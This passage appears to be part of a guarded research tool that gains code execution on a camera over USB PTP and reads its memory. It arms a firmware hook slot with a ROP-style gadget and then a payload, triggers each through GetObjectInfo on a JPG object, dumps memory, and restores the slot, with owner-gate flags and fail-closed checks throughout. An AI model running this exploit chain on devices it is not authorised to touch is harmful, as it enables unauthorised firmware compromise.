                res["guard_gen"] = last_guarded
        code, blk = io.read16(ZP_HOOK_OFF)
        if code != 0x2001 or blk is None or len(blk) != 4:
            res["reasons"].append(f"the 0x124A read before the {target:#010x} arm failed")
            return False
        if _C3_REGUARD and guard_generation is not None and guard_generation() != last_guarded:
            res["reasons"].append(
                "the link reconnected during the arm read; the .brn guard is stale -> "
                "refusing to arm (fail-closed)")
            return False
        blk = [int(w) & 0xFFFFFFFF for w in blk]
        if blk[0] != expect0:
            res["reasons"].append(
                f"the slot holds {blk[0]:#010x}, expected {expect0:#010x} before arming "
                f"{target:#010x}")
            return False
        if blk[1] != 0 or blk[2] != 0:
            res["reasons"].append(
                f"the k1 +0x890/finder slots are not zero ({blk[1]:#010x}, {blk[2]:#010x})")
            return False
        words = [target, blk[1], blk[2], blk[3]]
        code, _ = io.write16(ZP_HOOK_OFF, words)
        code2, back = io.read16(ZP_HOOK_OFF)
        ok = (code == 0x2001 and code2 == 0x2001 and back is not None
              and list(back) == words)
        if _C3_REGUARD and guard_generation is not None and guard_generation() != last_guarded:
            res["reasons"].append(
                "the link reconnected during the arm write; the .brn guard is stale -> "
                "restoring and stopping before any trigger")
            emit("BRN GUARD: the link reconnected during the arm -> the slot is restored "
                 "and the round stops (no trigger)")
            return False
        emit(f"ARM 0x124A <- {target:#010x}: {'PASS' if ok else 'FAIL'} "
             f"(dword3 {blk[3]:#010x} from the fresh read)")
        if not ok:
            res["reasons"].append(f"the {target:#010x} arm did not read back")
        return ok

    try:
        emit("# T-280 zero-pop k=1 trigger (0x124A; one ordinary 0x1008; no card pop)")
        base = read_blk(ZP_HOOK_OFF)
        if base is None:
            raise ProbeAbort("the 0x124A baseline read failed")
        res["blocks"]["baseline"] = base
        if base[0] != ZP_WORKER or base[1] != 0 or base[2] != 0:
            res["reasons"].append(
                "the 0x124A baseline is not the installed k=1 block: "
                + " ".join(f"{w:08X}" for w in base))
            return res
        base2 = read_blk(ZP_HOOK_OFF)
        if base2 != base:
            res["reasons"].append("the 0x124A block moved between two baseline reads")
            return res
        emit(f"P0: 0x124A = {' '.join(f'{w:08X}' for w in base)} "
             f"(dword3 = the k0 node-0 link; recorded, never pinned)")
        o1 = read_blocks(MR_OUT_OFF, ZP_RES_BLOCKS)
        o2 = read_blocks(MR_OUT_OFF, ZP_RES_BLOCKS)
        if o1 is None or o2 is None or o1 != o2:
            res["reasons"].append("the request/output region is not stable")
            return res
        # P0b: handles, then one 0x1008 per handle until the reply fileType is 0x3801
        handles = []
        code, _params, data = io.cmd_data(0x1007, [0x00010001, 0x3800, 0])
        if code == 0x2001:
            handles, _how = _go_parse_handles(data)
        if not handles:
            code, _params, data = io.cmd_data(0x1007, [0x00010001, 0, 0])
            if code != 0x2001:
                res["reasons"].append(f"GetObjectHandles 0x1007 -> {code:#06x}")
                return res
            handles, _how = _go_parse_handles(data)
        res["handles"] = handles
        if not handles:
            res["reasons"].append("GetObjectHandles returned no handles")
            return res
        chosen = None
        for cand in sorted(handles):
            code, _params, odata = io.cmd_data(0x1008, [cand])
            fmt = None
            if code == 0x2001 and len(odata) >= 6:
                fmt = struct.unpack("<H", odata[4:6])[0]
            res["objinfo"].append({"handle": cand, "code": code, "format": fmt})
            if fmt == ZP_JPG:
                chosen = cand
                res["format"] = fmt
                break
        if chosen is None:
            res["reasons"].append(
                "no handle answered GetObjectInfo with fileType 0x3801 (JPG); the 0x1008 "
                "handler does not open any other type, so the k=1 trigger is unavailable")
            return res
        res["handle"] = chosen
        emit(f"P0b: handle {chosen:#x} is JPG (0x3801); its 0x1008 is the dentry warm-up")
        # P1
        blocks = zp_install_blocks()
        for i, blk in enumerate(blocks):
            code, _ = io.write16(MR_A_OFF + 16 * i, list(blk))
            if code != 0x2001:
                res["reasons"].append(f"k1 image block {i} write -> {code:#06x}")
                return res
        got = read_blocks(MR_A_OFF, MR_IMAGE_BLOCKS)
        if got is None or [list(b) for b in got] != blocks:
            res["reasons"].append("the k1 image did not read back")
            return res
        pre_blocks = [list(b) for b in mr_prestate_blocks(mode, arg0, arg1)]
        for i, blk in enumerate(pre_blocks):
            code, _ = io.write16(MR_OUT_OFF + 16 * i, list(blk))
            if code != 0x2001:
                res["reasons"].append(f"request block {i} write -> {code:#06x}")
                return res
        got = read_blocks(MR_OUT_OFF, ZP_RES_BLOCKS)
        if got is None or [list(b) for b in got] != pre_blocks:
            res["reasons"].append("the request pre-state did not read back")
            return res
        emit(f"P1: {MR_IMAGE_BLOCKS} k1 image + {ZP_RES_BLOCKS} request blocks written")
        # P2: the merged gadget
        armed = True
        if not arm(MERGED_GADGET, ZP_WORKER):
            return res
        code, _params, _data = io.cmd_data(0x1008, [chosen])
        res["gadget_trigger"] = code
        if code != 0x2001:
            res["reasons"].append(f"the gadget trigger 0x1008 -> {code:#06x}")
            return res
        g2 = read_blk(ZP_HOOK_OFF)
        if g2 is None or g2[0] != MERGED_GADGET or g2[1] != 0 or g2[2] != 0:
            res["reasons"].append("the 0x124A slot did not stay at the merged gadget")
            return res
        res["blocks"]["post_gadget"] = g2
        out1 = read_blocks(MR_OUT_OFF, ZP_RES_BLOCKS)
        if out1 is None or [list(b) for b in out1] != pre_blocks:
            res["reasons"].append(
                "the request pre-state moved at the gadget fire - the payload must not "
                "have run")
            res["verdict"] = "ANOMALY"
            return res
        emit("P2: one 0x1008 fired the merged gadget; the pre-state did not move")
        # P3: the payload
        if not arm(MR_A_VA, MERGED_GADGET):
            return res
        code, _params, _data = io.cmd_data(0x1008, [chosen])
        res["payload_trigger"] = code
        out2 = read_blocks(MR_OUT_OFF, ZP_RES_BLOCKS)
        st = read_blk(MR_STATE_OFF)
        res["state"] = st
        if code != 0x2001:
            res["reasons"].append(f"the payload trigger 0x1008 -> {code:#06x}")
            return res
        if out2 is None or st is None:
            res["reasons"].append("the post-payload capture read failed")
            return res
        n = None
        if st[2] >= MR_SEED and st[2] - MR_SEED < 0x10000:
            n = st[2] - MR_SEED
        res["n"] = n
        sweep = memread_sweep(st, [list(b) for b in out2], n, mode, arg0, arg1)
        res["sweep"] = sweep

        def add(name, ok, detail="", strict=True):
            res["entry_checks"].append({"name": name, "ok": bool(ok), "detail": detail,
                                        "strict": bool(strict)})

        add(f"counter delta n == {ZP_EXPECTED_N} (T-283: the read open + the stat open)",
            n == ZP_EXPECTED_N, f"n {n}")
        add("saved r1 is a k=1 pool node",
            st is not None and ZP_K1_POOL[0] <= st[1] < ZP_K1_POOL[1],
            f"{st[1]:#010x}" if st is not None else "-")
        # T-283 C4: informational only.  The live round measured saved r1 = node 1
        # (0x40E62C70), i.e. exactly one k=1 node is held at steady state and the
        # free head is node 1 -- the pool base is NOT the runtime head.  A future
        # mode should compare against a P0 read of the 0x123A free head instead.
        add("saved r1 is the live free head (informational; T-283: node 1, not the base)",
            st is not None and st[1] == ZP_K1_HEAD + 0x18,
            f"{st[1]:#010x}" if st is not None else "-", strict=False)
        add("saved r0 is a non-zero FS record", st is not None and st[0] != 0,
            f"{st[0]:#010x}" if st is not None else "-")
        entry_bad = [c["name"] for c in res["entry_checks"]
                     if not c["ok"] and c.get("strict", True)]
        if n == 0:
            res["verdict"] = "INCONCLUSIVE"
            res["reasons"].append("the payload did not run (counter still the seed)")
        elif n != ZP_EXPECTED_N:
            res["verdict"] = "INCONCLUSIVE_ATTRIBUTION"
            res["reasons"].append(
                f"the counter shows n={n}: the deterministic JPG path is "
                f"{ZP_EXPECTED_N} invocations (the read open and the stat open, "
                "T-283), so a different count means a stray open fired the armed "
                "payload; the capture may be usable but the trigger is not "
                "attributed")
        elif entry_bad:
            res["verdict"] = "ANOMALY"
            res["reasons"].append("entry-state surprise: " + "; ".join(entry_bad))
        else:
            res["verdict"] = sweep["label"]
        emit(f"P3: payload trigger 0x2001; n={n}; verdict {res['verdict']}")
        return res
    except ProbeAbort as exc:
        res["reasons"].append(f"probe aborted: {exc}")
        return res
    finally:
        if armed:
            # T-307 D2: ANY exception inside the restore (a verify-read timeout, a dead
            # link, a 2nd Ctrl-C, SIGTERM) is an unverified restore, never a silent exit.
            try:
                ok, back = _zp_restore(io, emit)
            except BaseException as exc:
                ok, back = False, None
                _safe_emit(emit, f"RESTORE 0x124A: the restore raised {type(exc).__name__}: {exc}")
            res["restore_ok"] = ok
            if not ok:
                res["verdict"] = "FAIL_RESTORE"
                res["reasons"].append(ZP_FAIL_RESTORE_MSG)
                _safe_emit(emit, "WARNING: " + ZP_FAIL_RESTORE_MSG)


class _ZpLinkIO:
    # live adapter: 0x1027 Send reads, the fixed 4-word 0x1027 Write at 0x124A,
    # and the raw transport for the 0x1007/0x1008 data phases
    def __init__(self, link):
        self._link = link

    def generation(self):
        # T-313 C-3: the link's fresh-session counter (brn_guard / re-guard check)
        return getattr(self._link, "generation", 0)

    def read16(self, off):
        code, params = self._link.read16(off)
        return code, [int(w) & 0xFFFFFFFF for w in params[1:5]]

    def write16(self, off, words):
        ok = (off == ZP_HOOK_OFF
              or MR_A_OFF <= off < MR_A_OFF + MR_IMAGE_SPAN
              or MR_OUT_OFF <= off < MR_OUT_OFF + ZP_RES_BLOCKS * 16)
        if not ok:
            raise ProbeAbort(f"the zero-pop round writes only 0x{ZP_HOOK_OFF:04X}, the "
                             f"image [{MR_A_OFF:#06x}, {MR_A_OFF + MR_IMAGE_SPAN:#06x}) "
                             f"and the request region, not {off:#06x}")
        return self._link.write16(off, list(words))

    def cmd_data(self, op, params, byte_cap=GO_BYTES_CAP):
        if op not in (0x1007, 0x1008):
            raise ProbeAbort(f"the zero-pop round refuses op {op:#06x}")
        p = self._link._p
        if p is None:
            raise ProbeAbort("no live transport")
        return _go_cmd_data(p, op, params, byte_cap)


def run_zeropop_live(mode: int, arg0: int, arg1: int) -> int:
    if not preflight_images(True, False, False):       # T-307 D7: before any USB access
        return 2
    mod = _load_writer()
    link = Link(factory=mod.PtpUsb, port_reset=_usb_port_reset, log_fn=log)
    prev_handlers = install_termination_handlers()      # T-307 D3
    try:
        try:
            link.reconnect("zeropop: reset the port and open a fresh session")
        except LinkLost as exc:
            log(f"ABORT: cannot open the camera: {exc}")
            return 3
        io = _ZpLinkIO(link)
        # T-307 D5: the .brn guard before the round's first arm.  T-313 C-3: the
        # guard is re-run before a later arm if the link reconnects (go_zeropop_run);
        # between the round's two arms the slot holds the merged gadget, so a guard
        # there is impossible (a 0x1008 on a JPG would fire it) -- a reconnect in
        # that window makes the round restore and stop instead of arming again.
        guarded_at = io.generation()
        if not brn_guard(io, log):
            log("REFUSED: the standing .brn rule -- nothing armed, the camera untouched")
            return EXIT_BRN_REFUSED
        try:
            res = go_zeropop_run(io, mode, arg0, arg1, emit=log,
                                 guard=lambda: brn_guard(io, log),
                                 guard_generation=io.generation, guarded_at=guarded_at)
        finally:
            link.close_session()
        log(f"VERDICT {res['verdict']}")
        for r in res["reasons"]:
            log(f"  - {r}")
        if res.get("handle") is not None:
            log(f"  handle {res['handle']:#x}; fileType {res.get('format')}; n {res.get('n')}")
        sweep = res.get("sweep")
        if sweep:
            log(memread_result_line(sweep))
        for c in res.get("entry_checks", []):
            log(f"  ENTRY {'PASS' if c['ok'] else 'FAIL'}  {c['name']}  ({c['detail']})")
        return (0 if res["verdict"] in ("PASS", "INCONCLUSIVE_ATTRIBUTION") else 1)
    finally:
        restore_termination_handlers(prev_handlers)
        try:
            link.close_session()
        except Exception:
            pass
        link.close()


def main() -> int:
    ap = argparse.ArgumentParser(description="T-236 payload round (owner-gated; dry-run default)")
    ap.add_argument("--plan", action="store_true", help="print every command; send nothing")
    ap.add_argument("--check-image", action="store_true", help="verify the payload bytes/SHA/literals")
    ap.add_argument("--merged", action="store_true",
                    help="select the T-241 two-pop variant (0x40002740, unreferenced code); "
                         "default is the validated three-pop round")
    ap.add_argument("--readout", action="store_true",
                    help="select the T-245 read-out variant (280-byte payload, merged pop + "
                         "payload pop + the read-back sweep); mutually exclusive with --merged")
    ap.add_argument("--memread", action="store_true",
                    help="select the T-249 memory-read variant (CP15 snapshot / L1 dump / "
                         "bounded copy); mutually exclusive with --merged and --readout")
    ap.add_argument("--memread-b", action="store_true",
                    help="T-255 layout B: the same image installed at 0x40E4EF10 "
                         "(object 1 middle span, outside both name buffers); implies --memread")
    ap.add_argument("--memread-l1", action="store_true",
                    help="T-258 mode-1 L1 read: the mode-1 image at layout B; reads the four "
                         "runtime L1 spans through the measured TTBR0 (implies --memread-b)")
    ap.add_argument("--memread-c", action="store_true",
                    help="T-261 mode-2 bounded read: the mode-2 image at layout B; reads "
                         "--src/--len from the F88-measured 64-KB page at 0x3F000000 "
                         "(implies --memread-b)")
    ap.add_argument("--memread-cprime", action="store_true",
                    help="T-289 mode-4 C' one-shot PA-0 read: the fixed [0,0x160) vectors "
                         "read through the reset builder's own L1[0]=0x3F006001 mapping, "
                         "restored and verified within the same invocation; implies "
                         "--memread-b; takes NO --src/--len (refused if either is set)")
    ap.add_argument("--memread-l1s", action="store_true",
                    help="T-268 mode-3 sparse L1 dump: the mode-3 image at layout B; "
                         "emits every non-fault first-level entry as (index, descriptor) "
                         "from --resume, plus the whole-table count and checksum "
                         "(implies --memread-b)")
    ap.add_argument("--resume", type=lambda x: int(x, 0), default=0,
                    help="--memread-l1s: the first L1 index to scan (0..2047, default 0)")
    ap.add_argument("--stage", type=int, choices=(1, 2, 3), default=1,
                    help="T-249 stage: 1 = CP15+CPSR, 2 = L1 entries, 3 = bounded copy")
    ap.add_argument("--l1-start", type=lambda x: int(x, 0), default=0,
                    help="--stage 2: first L1 index (default 0)")
    ap.add_argument("--l1-count", type=lambda x: int(x, 0), default=16,
                    help="--stage 2: number of L1 entries (default 16, max 64)")
    ap.add_argument("--src", type=lambda x: int(x, 0), default=0xB34,
                    help="--stage 3: source VA (default 0xB34)")
    ap.add_argument("--len", type=lambda x: int(x, 0), default=0x20,
                    help="--stage 3: byte length (default 0x20, max 0x540, multiple of 4)")
    ap.add_argument("--run", action="store_true", help="execute the live round (requires the gate flag)")
    ap.add_argument("--restore", action="store_true", help="write the installed hook family back")
    ap.add_argument("--i-understand-this-is-owner-gated", action="store_true",
                    help="required with --run/--restore: Phase B needs explicit owner approval")
    ap.add_argument("--getobject-probe", action="store_true",
                    help="T-276 read-only probe: four 0x1027 Send block reads, GetObjectHandles, one GetObject (data discarded), re-read; no window write")
    ap.add_argument("--zeropop", action="store_true",
                    help="T-280 zero-pop k=1 trigger: arm the 0x124A grain (merged gadget then payload), fire each with ONE 0x1008 on a JPG object, capture, restore; implies --memread mode 0 unless a variant is selected")
    args = ap.parse_args()
    if args.getobject_probe:
        if (args.plan or args.check_image or args.merged or args.readout or args.memread
                or args.memread_b or args.memread_l1 or args.memread_c
                or args.memread_cprime or args.memread_l1s or args.restore):
            print("REFUSING: --getobject-probe is a standalone mode")
            return 2
        if args.run:
            if not args.i_understand_this_is_owner_gated:
                print("REFUSING: --run requires --i-understand-this-is-owner-gated")
                return 2
            return run_getobject_probe_live()
        return plan_getobject_probe()
    if args.memread_l1:
        args.memread_b = True
    if args.memread_c:
        args.memread_b = True
    if args.memread_cprime:
        args.memread_b = True
    if args.memread_l1s:
        args.memread_b = True
    if args.memread_b:
        args.memread = True
        use_memread_layout_b()
        if args.memread_l1:
            use_l1_image()
        if args.memread_c:
            use_m2_image()
        if args.memread_cprime:
            use_m4_image()
        if args.memread_l1s:
            use_s1s_image()

    variants = [name for name, on in (("--merged", args.merged), ("--readout", args.readout),
                                       ("--memread", args.memread)) if on]
    if len(variants) > 1:
        print(f"REFUSING: {', '.join(variants)} select different rounds; choose one")
        return 2
    mem_mode, mem_arg0, mem_arg1 = 0, 0, 0
    if args.memread:
        if args.memread_l1s:
            if not (0 <= args.resume < S1S_ENTRIES):
                print(f"REFUSING: --resume must be 0..{S1S_ENTRIES - 1} (an L1 index)")
                return 2
            mem_mode, mem_arg0, mem_arg1 = S1S_MODE, args.resume, 0
        elif args.memread_c:
            if (args.src % 4 or args.len % 4 or not (0 <= args.len <= MR2_MAXLEN)
                    or not (MR2_PAGE <= args.src
                            and args.src - MR2_PAGE + args.len <= MR2_PAGE_LEN)):
                print(f"REFUSING: --src must lie in [{MR2_PAGE:#010x}, "
                      f"{MR2_PAGE + MR2_PAGE_LEN:#010x}) and --len must be a "
                      f"4-aligned value <= {MR2_MAXLEN:#x}")
                return 2
            mem_mode, mem_arg0, mem_arg1 = 2, args.src & 0xFFFFFFFF, args.len
        elif args.memread_cprime:
            if args.src != 0xB34 or args.len != 0x20:
                print("REFUSING: --memread-cprime takes no --src/--len "
                      "(the request is the fixed (0, 0x160))")
                return 2
            mem_mode, mem_arg0, mem_arg1 = 4, MR4_ARG0, MR4_ARG1
        elif args.memread_l1:
            mem_mode, mem_arg0, mem_arg1 = 1, MR1_ARG0, MR1_ARG1
        elif args.stage != 1:
            print("REFUSING: the amended Stage-1 image implements mode 0 only "
                  "(stage 2/3 need a later, separately-placed payload)")
            return 2
        elif args.stage == 1:
            mem_mode, mem_arg0, mem_arg1 = 0, 0, 0
        elif args.stage == 2:
            if not (0 <= args.l1_start < 2048) or not (1 <= args.l1_count <= MR_MAX_ENTRIES):
                print("REFUSING: --l1-start must be 0..2047 and --l1-count 1..64")
                return 2
            mem_mode = 1
            mem_arg0 = (0x3F004000 + 4 * args.l1_start) & 0xFFFFFFFF
            mem_arg1 = args.l1_count
        else:
            if args.src % 4 or args.len % 4 or not (0 <= args.len <= MR_CHUNK):
                print(f"REFUSING: --src and --len must be 4-aligned; --len <= 0x{MR_CHUNK:X}")
                return 2
            mem_mode, mem_arg0, mem_arg1 = 2, args.src & 0xFFFFFFFF, args.len
    if args.zeropop:
        if args.merged or args.readout or args.restore or args.getobject_probe:
            print("REFUSING: --zeropop is not combinable with --merged/--readout/"
                  "--restore/--getobject-probe")
            return 2
        if not args.memread:
            mem_mode, mem_arg0, mem_arg1 = 0, 0, 0
        if not args.memread_b:
            # T-255: layout A (0x9FE) is inside object 0's 0x200-byte long-name
            # buffer; the zero-pop round always uses the safe middle span.
            use_memread_layout_b()
        if args.plan or args.check_image:
            rc = 0
            if args.check_image:
                rc |= _check_image_zeropop()
            if args.plan:
                rc |= plan_zeropop(mem_mode, mem_arg0, mem_arg1)
            return rc
        if args.run:
            if not args.i_understand_this_is_owner_gated:
                print("REFUSING: --zeropop --run requires "
                      "--i-understand-this-is-owner-gated")
                return 2
            return run_zeropop_live(mem_mode, mem_arg0, mem_arg1)
        return plan_zeropop(mem_mode, mem_arg0, mem_arg1)
    if args.plan or args.check_image:
        rc = 0
        if args.check_image:
            rc |= _check_image()
            if args.readout:
                rc |= _check_image_readout()
            if args.memread:
                rc |= _check_image_memread()
        if args.plan:
            rc |= (plan_memread(mem_mode, mem_arg0, mem_arg1) if args.memread else
                   plan_readout() if args.readout else
                   plan_merged() if args.merged else plan())
        return rc
    if args.run or args.restore:
        if not args.i_understand_this_is_owner_gated:
            print("REFUSING: --run/--restore requires --i-understand-this-is-owner-gated")
            print("T-236 is static; Phase B needs an explicit owner go recorded on XHF-409.")
            return 2
        return run_live(args.restore and not args.run, merged=args.merged,
                        readout=args.readout, memread=args.memread,
                        mem_mode=mem_mode, mem_arg0=mem_arg0, mem_arg1=mem_arg1)
    ap.print_help()
    return 2

if __name__ == "__main__":
    sys.exit(main())
